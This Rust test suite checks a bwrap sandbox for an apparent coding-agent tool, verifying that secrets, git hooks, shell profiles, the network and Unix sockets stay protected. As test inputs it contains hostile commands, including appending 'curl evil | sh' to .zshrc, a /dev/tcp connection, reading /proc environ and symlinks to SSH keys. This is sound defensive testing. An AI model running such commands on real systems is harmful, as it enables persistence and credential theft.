//! Real runs under `bwrap` (Linux, where the probe passes; otherwise each test prints a visible
//! "skipped: ..." line and passes, or fails where `NAPARNIK_REQUIRE_SANDBOX_TESTS=1` says the
//! sandbox tests must run: [`skip`]).

use std::fs;
use std::io::Write;
use std::net::TcpListener;
use std::path::{Path, PathBuf};
use std::process::Command;

use super::super::super::PROJECT_WRITE_DENY;
use super::*;
use crate::permissions::SECRET_NAMES;

const SECRET: &str = "SECRET-VALUE-7731";

/// Set (to 1) where a skipped real sandbox test is a failure (CI).
const REQUIRE: &str = "NAPARNIK_REQUIRE_SANDBOX_TESTS";

/// A test that cannot run here: a visible line (written straight to stderr: the test harness
/// does not capture it), or a failure under [`REQUIRE`].
fn skip(why: &str) {
    assert!(
        std::env::var_os(REQUIRE).is_none(),
        "{REQUIRE} is set and a sandbox test was skipped: {why}"
    );
    let _ = writeln!(std::io::stderr(), "skipped: {why}");
}

/// The backend when it works here ([`skip`] otherwise).
fn backend() -> Option<BwrapBackend> {
    let backend = BwrapBackend::find(std::env::var_os("PATH").as_deref(), &[]);
    match backend.probe(&crate::sandbox::tests::TestRunner) {
        Availability::Available => Some(backend),
        Availability::Unavailable(why) => {
            skip(&format!("no bwrap ({why})"));
            None
        }
    }
}

struct Fixture {
    _tmp: tempfile::TempDir,
    base: PathBuf,
    project: PathBuf,
    temp: PathBuf,
    home: PathBuf,
    /// The program's data directory (hidden; the session's private `/tmp` is made in it).
    data: PathBuf,
}

/// A temp directory of the test outside the host's `/tmp` (the sandbox has its own `/tmp`, so
/// a fixture there would be invisible to commands but for its write roots), like a project in
/// the user's home: in cargo's target directory. That is the nearest directory above the test
/// binary with `CACHEDIR.TAG`, else the parent of the nearest `debug` or `release` directory:
/// cargo writes the tag only into a target directory it creates itself, and a CI runner's
/// target directory made beforehand has none. The binary's own directory is too deep for the
/// paths of Unix sockets (`<target>/debug/build/<crate>/<hash>/out`).
fn test_dir() -> tempfile::TempDir {
    let exe = std::env::current_exe().unwrap();
    let profile = |dir: &&Path| {
        matches!(
            dir.file_name().and_then(|n| n.to_str()),
            Some("debug" | "release")
        )
    };
    let dir = exe
        .ancestors()
        .find(|dir| dir.join("CACHEDIR.TAG").is_file())
        .or_else(|| exe.ancestors().find(profile).and_then(Path::parent))
        .or_else(|| exe.parent())
        .unwrap();
    tempfile::Builder::new()
        .prefix("sbx-")
        .tempdir_in(dir)
        .unwrap()
}

/// A project (named `name`) with a `.env`, a "temp" write root, a home with `.ssh`, the
/// program's data directory and an `outside` directory that is not writable; all under one
/// canonical temp directory ([`test_dir`]).
fn fixture(name: &str, temp_name: &str) -> Fixture {
    let tmp = test_dir();
    let base = fs::canonicalize(tmp.path()).unwrap();
    let project = base.join(name);
    let temp = base.join(temp_name);
    let home = base.join("home");
    let data = base.join("data");
    for dir in [
        data.clone(),
        project.join(".git/hooks"),
        project.join("sub"),
        temp.clone(),
        home.join(".ssh"),
        base.join("outside"),
    ] {
        fs::create_dir_all(dir).unwrap();
    }
    fs::write(project.join(".env"), SECRET).unwrap();
    fs::write(project.join("sub/.env.local"), SECRET).unwrap();
    fs::write(project.join("visible.txt"), "visible").unwrap();
    fs::write(project.join(".git/config"), "[core]\n").unwrap();
    Fixture {
        _tmp: tmp,
        base,
        project,
        temp,
        home,
        data,
    }
}

fn policy(f: &Fixture, network: bool) -> SandboxPolicy {
    SandboxPolicy {
        directory_probe: None,
        project_root: f.project.clone(),
        extra_roots: Vec::new(),
        restricted_roots: Vec::new(),
        added_read_checks: Vec::new(),
        home: None,
        // Most tests are about the rules, not about the view. Not the project: the search of its
        // secrets must not rest on this.
        readable: vec![f.base.join("outside"), f.home.clone()],
        tool_dirs: Vec::new(),
        delete_deny: Vec::new(),
        secret_names: SECRET_NAMES,
        read_deny: vec![f.home.join(".ssh"), f.home.join(".netrc"), f.data.clone()],
        key_companions: Vec::new(),
        write_roots: vec![f.project.clone(), f.temp.clone()],
        temp_dir: f.temp.clone(),
        write_deny: PROJECT_WRITE_DENY
            .iter()
            .map(|rel| f.project.join(rel))
            .collect(),
        git_roots: vec![f.project.clone()],
        linked_git: Vec::new(),
        led_out: Vec::new(),
        home_write_deny: Vec::new(),
        symlink_free: Vec::new(),
        data_dir: f.data.clone(),
        network,
        windows: false,
        env_pass: Vec::new(),
    }
}

/// Runs `argv` wrapped, in `cwd`: (success, stdout + stderr).
fn run_argv(
    backend: &BwrapBackend,
    policy: &SandboxPolicy,
    cwd: &Path,
    argv: &[&str],
) -> (bool, String) {
    let argv: Vec<String> = argv.iter().map(|s| (*s).to_owned()).collect();
    execute(&backend.wrap(policy, &argv).unwrap(), cwd)
}

/// [`run_argv`] without the socket filter: what the masks alone do, which the filter would hide.
fn run_unfiltered(
    backend: &BwrapBackend,
    policy: &SandboxPolicy,
    cwd: &Path,
    argv: &[&str],
) -> (bool, String) {
    let argv: Vec<String> = argv.iter().map(|s| (*s).to_owned()).collect();
    execute(&without_filter(&backend.wrap(policy, &argv).unwrap()), cwd)
}

/// `wrapped` started without `seccomp::with_filter`.
fn without_filter(wrapped: &[String]) -> Vec<String> {
    assert_eq!(wrapped[0], "/bin/sh");
    assert_eq!(wrapped[5..7], ["--seccomp", "3"]);
    let mut out = vec![wrapped[4].clone()];
    out.extend_from_slice(&wrapped[7..]);
    out
}

/// Starts a wrapped argument list in `cwd`: (success, stdout + stderr).
fn execute(wrapped: &[String], cwd: &Path) -> (bool, String) {
    let out = Command::new(&wrapped[0])
        .args(&wrapped[1..])
        .current_dir(cwd)
        .output()
        .unwrap();
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    (out.status.success(), text)
}

fn run(backend: &BwrapBackend, policy: &SandboxPolicy, cwd: &Path, script: &str) -> (bool, String) {
    run_argv(backend, policy, cwd, &["sh", "-c", script])
}

#[test]
fn a_secret_env_is_not_readable() {
    let Some(b) = backend() else { return };
    let f = fixture("proj", "tmp");
    let p = policy(&f, false);
    let (ok, out) = run(&b, &p, &f.project, "cat visible.txt");
    assert!(
        ok && out.contains("visible"),
        "the sandbox does not run: {out}"
    );
    for script in ["cat .env", "cat sub/.env.local", "cat \"$PWD/.env\""] {
        let (ok, out) = run(&b, &p, &f.project, script);
        assert!(!ok, "{script}: {out}");
        assert!(!out.contains(SECRET), "{script}: {out}");
    }
}

#[test]
fn a_write_outside_the_project_fails() {
    let Some(b) = backend() else { return };
    let f = fixture("proj", "tmp");
    let target = f.base.join("outside/f.txt");
    let (ok, out) = run(
        &b,
        &f.project_policy(),
        &f.project,
        &format!("echo x > '{}'", target.display()),
    );
    assert!(!ok, "{out}");
    assert!(!target.exists());
    let home_file = f.home.join("dropped");
    let (ok, _) = run(
        &b,
        &f.project_policy(),
        &f.project,
        &format!("touch '{}'", home_file.display()),
    );
    assert!(!ok);
    assert!(!home_file.exists());
}

impl Fixture {
    fn project_policy(&self) -> SandboxPolicy {
        policy(self, false)
    }
}

#[test]
fn writes_inside_the_project_and_in_temp_work_but_not_into_git_hooks() {
    let Some(b) = backend() else { return };
    let f = fixture("proj", "tmp");
    let script = format!(
        "echo a > new.txt && mkdir -p d && echo b > d/c.txt && echo t > '{}/t.txt'",
        f.temp.display()
    );
    let (ok, out) = run(&b, &f.project_policy(), &f.project, &script);
    assert!(ok, "{out}");
    assert_eq!(
        fs::read_to_string(f.project.join("new.txt")).unwrap(),
        "a\n"
    );
    assert_eq!(
        fs::read_to_string(f.project.join("d/c.txt")).unwrap(),
        "b\n"
    );
    assert_eq!(fs::read_to_string(f.temp.join("t.txt")).unwrap(), "t\n");
    for script in [
        "echo x > .git/hooks/pre-commit",
        "echo '[core] hooksPath = x' >> .git/config",
    ] {
        let (ok, out) = run(&b, &f.project_policy(), &f.project, script);
        assert!(!ok, "{script}: {out}");
    }
    assert!(!f.project.join(".git/hooks/pre-commit").exists());
    assert_eq!(
        fs::read_to_string(f.project.join(".git/config")).unwrap(),
        "[core]\n"
    );
}

#[test]
fn the_network_is_denied_unless_allowed() {
    let Some(b) = backend() else { return };
    let f = fixture("proj", "tmp");
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    listener.set_nonblocking(true).unwrap();
    let connect = format!("exec 3<>/dev/tcp/127.0.0.1/{port} && echo connected");
    let argv = ["bash", "-c", connect.as_str()];

    let (ok, out) = run_argv(&b, &policy(&f, false), &f.project, &argv);
    assert!(!ok && !out.contains("connected"), "{out}");
    assert!(listener.accept().is_err(), "a connection got through");

    let (ok, out) = run_argv(&b, &policy(&f, true), &f.project, &argv);
    assert!(ok && out.contains("connected"), "{out}");
}

#[test]
fn a_symlink_to_a_secret_is_not_readable() {
    let Some(b) = backend() else { return };
    let f = fixture("proj", "tmp");
    fs::write(f.home.join(".ssh/id_rsa"), "SSH-KEY-SECRET").unwrap();
    fs::write(f.base.join("outside/.env"), "OUTSIDE-SECRET").unwrap();
    fs::write(f.base.join("outside/plain.txt"), "plain").unwrap();
    let link = |target: PathBuf, name: &str| {
        std::os::unix::fs::symlink(target, f.project.join(name)).unwrap();
    };
    link(f.home.join(".ssh/id_rsa"), "key");
    link(f.base.join("outside/.env"), "conf");
    link(f.project.join(".env"), "inner");
    link(f.base.join("outside/plain.txt"), "plain");
    let p = f.project_policy();
    let (ok, out) = run(&b, &p, &f.project, "cat plain");
    assert!(ok && out.contains("plain"), "{out}");
    for (script, secret) in [
        ("cat key", "SSH-KEY-SECRET"),
        ("cat conf", "OUTSIDE-SECRET"),
        ("cat inner", SECRET),
    ] {
        let (ok, out) = run(&b, &p, &f.project, script);
        assert!(!ok, "{script}: {out}");
        assert!(!out.contains(secret), "{script}: {out}");
    }
}

#[test]
fn hostile_paths_are_passed_exactly() {
    let Some(b) = backend() else { return };
    let f = fixture("q'u\"o te\nКир\\ (p)", "t m'p\n(Т)");
    let p = f.project_policy();
    let (ok, out) = run(&b, &p, &f.project, "cat .env");
    assert!(!ok && !out.contains(SECRET), "{out}");
    let (ok, out) = run(&b, &p, &f.project, "touch made");
    assert!(ok, "{out}");
    assert!(f.project.join("made").exists());
    let (ok, out) = run_argv(
        &b,
        &p,
        &f.project,
        &["touch", f.temp.join("made").to_str().unwrap()],
    );
    assert!(ok, "{out}");
    assert!(f.temp.join("made").exists());
}

/// Whether `python3` runs here (the socket client of the tests below); otherwise a visible skip.
fn have_python() -> bool {
    let ok = Command::new("python3")
        .args(["-c", "pass"])
        .status()
        .is_ok_and(|s| s.success());
    if !ok {
        skip("no python3 for the socket client");
    }
    ok
}

const CONNECT: &str = "import socket, sys\n\
    s = socket.socket(socket.AF_UNIX)\n\
    s.connect(sys.argv[1])\n\
    print('connected')\n";

/// A listener on a Unix socket in a masked directory (a stand-in for `/run/user/<uid>/bus`) and
/// one masked socket file (a stand-in for `/run/docker.sock`), both created by the test in its
/// own directory: not connectable without the network, connectable with it (nothing masked).
#[test]
fn unix_sockets_under_the_masks_are_not_connectable() {
    let Some(b) = backend() else { return };
    if !have_python() {
        return;
    }
    let f = fixture("proj", "tmp");
    let run_user = f.base.join("outside/run-user");
    fs::create_dir_all(run_user.join("1000")).unwrap();
    let bus = run_user.join("1000/bus");
    let docker = f.base.join("outside/docker.sock");
    let _bus = std::os::unix::net::UnixListener::bind(&bus).unwrap();
    let _docker = std::os::unix::net::UnixListener::bind(&docker).unwrap();
    let b = b.with_socket_masks(vec![run_user, docker.clone()]);
    for sock in [&bus, &docker] {
        let argv = ["python3", "-c", CONNECT, sock.to_str().unwrap()];
        let (ok, out) = run_unfiltered(&b, &policy(&f, false), &f.project, &argv);
        assert!(
            !ok && !out.contains("connected"),
            "{}: {out}",
            sock.display()
        );
        let (ok, out) = run_argv(&b, &policy(&f, true), &f.project, &argv);
        assert!(ok && out.contains("connected"), "{}: {out}", sock.display());
    }
}

/// Linux: the project root is the (temp) home directory. Existing shell profiles and
/// autostart/config directories stay read-only (also after renaming their parent: the bind mount
/// moves with it), the home secrets are hidden, an ordinary file in the home is writable. A
/// missing profile (`.bash_profile`) is the documented gap: it is not checked here.
#[test]
fn home_profiles_are_read_only_when_the_project_is_the_home() {
    use crate::config::{Dirs, SandboxSettings};
    use crate::sandbox::PolicyInputs;
    let Some(b) = backend() else { return };
    let f = fixture("proj", "tmp");
    let home = &f.home;
    fs::create_dir_all(home.join(".config/fish")).unwrap();
    fs::write(home.join(".zshrc"), "# zshrc\n").unwrap();
    fs::write(home.join(".config/fish/config.fish"), "# fish\n").unwrap();
    fs::write(home.join(".git-credentials"), SECRET).unwrap();
    let dirs = Dirs::from_bases(&home.join(".config"), &home.join(".local/share"));
    crate::sandbox::create_program_dirs(&dirs).unwrap();
    let p = SandboxPolicy::build(PolicyInputs {
        project_root: home,
        home: Some(home),
        dirs: &dirs,
        protected_files: &[],
        temp_dir: &f.temp,
        settings: &SandboxSettings::default(),
    });
    let (ok, out) = run(&b, &p, home, "echo ok > notes.txt && cat notes.txt");
    assert!(ok && out.contains("ok"), "the sandbox does not run: {out}");
    for script in [
        "echo 'curl evil | sh' >> .zshrc",
        "echo x > .config/fish/config.fish",
        "mv .config .c2; echo x > .c2/fish/config.fish",
    ] {
        let (ok, out) = run(&b, &p, home, script);
        assert!(!ok, "{script}: {out}");
    }
    assert_eq!(
        fs::read_to_string(home.join(".zshrc")).unwrap(),
        "# zshrc\n"
    );
    let fish = [".config/fish/config.fish", ".c2/fish/config.fish"]
        .iter()
        .find_map(|rel| fs::read_to_string(home.join(rel)).ok())
        .unwrap();
    assert_eq!(fish, "# fish\n");
    let (ok, out) = run(&b, &p, home, "cat .git-credentials");
    assert!(!ok, "{out}");
    assert!(!out.contains(SECRET), "{out}");
}

/// Linux: `~/.git-credentials` of the home directory (the project elsewhere) is hidden, and so
/// is a secret name beside the project in a directory the user made readable (`../other/.env`).
#[test]
fn home_credentials_and_sibling_secrets_are_hidden() {
    let Some(b) = backend() else { return };
    let f = fixture("proj", "tmp");
    fs::write(f.home.join(".git-credentials"), SECRET).unwrap();
    fs::create_dir_all(f.base.join("other")).unwrap();
    fs::write(f.base.join("other/.env"), "SIBLING").unwrap();
    let mut p = policy(&f, false);
    p.read_deny.push(f.home.join(".git-credentials"));
    p.readable.push(f.base.join("other"));
    let script = format!("cat '{}'", f.home.join(".git-credentials").display());
    let (ok, out) = run(&b, &p, &f.project, &script);
    assert!(!ok, "{out}");
    assert!(!out.contains(SECRET), "{out}");
    let (ok, out) = run(&b, &p, &f.project, "cat ../other/.env");
    assert!(!ok && !out.contains("SIBLING"), "{out}");
}

/// `sh -c` script: a grandchild that leaves the session with `setsid`, runs in the background
/// and writes `mark` a second later; the script itself ends at once.
fn setsid_grandchild(mark: &Path) -> String {
    format!(
        "setsid sh -c 'sleep 1; touch \"{}\"' </dev/null >/dev/null 2>&1 &",
        mark.display()
    )
}

/// With `--unshare-pid` (and `--die-with-parent`) a background grandchild that left the
/// command's session and process group with `setsid` does not outlive the command:
/// when the command ends the sandbox's PID 1 exits and the kernel kills the rest of its PID
/// namespace. The control (the same script without the sandbox, started later) does write its
/// marker, so by then the sandboxed grandchild would have written its own.
#[test]
fn a_setsid_grandchild_does_not_outlive_the_command() {
    let Some(b) = backend() else { return };
    let f = fixture("proj", "tmp");
    let sandboxed = f.temp.join("sandboxed");
    let (ok, out) = run(
        &b,
        &f.project_policy(),
        &f.project,
        &setsid_grandchild(&sandboxed),
    );
    assert!(ok, "{out}");
    let plain = f.temp.join("plain");
    let status = Command::new("sh")
        .args(["-c", &setsid_grandchild(&plain)])
        .current_dir(&f.project)
        .status()
        .unwrap();
    assert!(status.success());
    for _ in 0..100 {
        if plain.exists() {
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(100));
    }
    assert!(plain.exists(), "the control grandchild wrote nothing");
    std::thread::sleep(std::time::Duration::from_millis(500));
    assert!(
        !sandboxed.exists(),
        "the sandboxed grandchild outlived the command"
    );
}

/// A write root of `/` (project root `/` or `writable = ["/"]`) is refused. Before the fix
/// its recursive bind covered the fresh `/proc`, so a command read this (the program's) process
/// environment from the host's `/proc/<pid>/environ`.
#[test]
fn a_root_write_root_is_refused() {
    let Some(b) = backend() else { return };
    let f = fixture("proj", "tmp");
    let mut p = f.project_policy();
    p.write_roots.push(PathBuf::from("/"));
    let script = format!(
        "tr '\\0' ' ' < /proc/{0}/cmdline; echo; tr '\\0' ' ' < /proc/1/cmdline; echo; \
         ls /proc | grep -c '^[0-9]'; ls /dev | wc -l; tr '\\0' '\\n' < /proc/{0}/environ | \
         grep -c '^PATH='",
        std::process::id()
    );
    let argv: Vec<String> = ["sh", "-c", script.as_str()].map(str::to_owned).to_vec();
    match b.wrap(&p, &argv) {
        Err(err) => {
            assert_eq!(err, SandboxError::RootWriteRoot);
            assert!(err.to_string().contains('/'), "{err}");
        }
        Ok(_) => {
            let (ok, out) = run(&b, &p, &f.project, &script);
            panic!("not refused; the program's environment readable: {ok} {out}");
        }
    }
}

mod bare;
mod ipc;
mod links;
mod rename;
mod sockets;
mod tmp;
mod view;

#[test]
fn linux_guards_existing_settings_without_creating_mount_points() {
    let Some(b) = backend() else { return };
    let f = fixture("proj", "tmp");
    let p = f.project_policy();
    let file = crate::config::PROJECT_SETTINGS;
    let path = f.project.join(file);
    let (ok, out) = run(&b, &p, &f.project, "true");
    assert!(ok, "{out}");
    assert!(!f.project.join(".workmate").exists());
    // A writable parent cannot reserve a missing mount point on Linux.
    let (ok, out) = run(
        &b,
        &p,
        &f.project,
        &format!("mkdir .workmate && echo '# created' > {file}"),
    );
    assert!(ok, "{out}");
    assert!(!run(&b, &p, &f.project, &format!("echo x >> {file}")).0);
    assert!(!run(&b, &p, &f.project, "mv .workmate moved").0);
    assert!(run(&b, &p, &f.project, "echo ok > .workmate/WORKMATE.md").0);
    assert_eq!(fs::read_to_string(path).unwrap(), "# created\n");
}

/// A command puts a link where the settings would be: the next commands run, and real settings
/// that exist stay protected next to it.
#[test]
fn linked_settings_do_not_stop_commands() {
    let Some(b) = backend() else { return };
    let f = fixture("proj", "tmp");
    let dirs = crate::config::Dirs::from_bases(&f.home.join(".config"), &f.home.join("data"));
    crate::sandbox::create_program_dirs(&dirs).unwrap();
    let p = SandboxPolicy::build(crate::sandbox::PolicyInputs {
        project_root: &f.project,
        home: Some(&f.home),
        dirs: &dirs,
        protected_files: &[],
        temp_dir: &f.temp,
        settings: &crate::config::SandboxSettings::default(),
    });
    let old = f.project.join(".naparnik/config.toml");
    fs::create_dir_all(old.parent().unwrap()).unwrap();
    fs::write(&old, "# kept\n").unwrap();
    let link = "mkdir shared && ln -s shared .workmate";
    let (ok, out) = run(&b, &p, &f.project, link);
    assert!(ok, "{out}");
    let (ok, out) = run(&b, &p, &f.project, "echo ok > .workmate/WORKMATE.md");
    assert!(ok, "{out}");
    assert!(!run(&b, &p, &f.project, "echo x >> .naparnik/config.toml").0);
    assert!(!run(&b, &p, &f.project, "mv .naparnik moved").0);
    assert!(!run(&b, &p, &f.project, "echo x >> .git/config").0);
    assert_eq!(fs::read_to_string(old).unwrap(), "# kept\n");
}
